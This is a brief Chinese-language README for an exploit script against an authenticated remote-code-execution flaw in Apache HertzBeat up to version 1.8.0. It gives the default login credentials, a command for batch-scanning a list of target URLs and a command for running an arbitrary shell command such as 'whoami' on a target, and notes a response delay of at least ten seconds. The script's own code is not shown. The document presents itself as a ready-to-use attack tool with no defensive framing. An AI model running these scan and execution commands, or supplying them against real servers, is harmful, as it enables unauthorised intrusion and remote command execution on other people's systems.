# Apache HertzBeat 授权RCE

你可以通过默认账号密码`admin` , `hertzbeat` 来登录验证这个漏洞。

受影响版本: <= `1.8.0`

脚本使用:
批量扫描

```bash
python3 exploit.py scan -f url.txt
```
命令执行:
```bash
python3 exploit.py exp -u "http://127.0.0.1:1157" "whoami"
```

> 值得注意的是它延迟获取响应时间最低为 10s
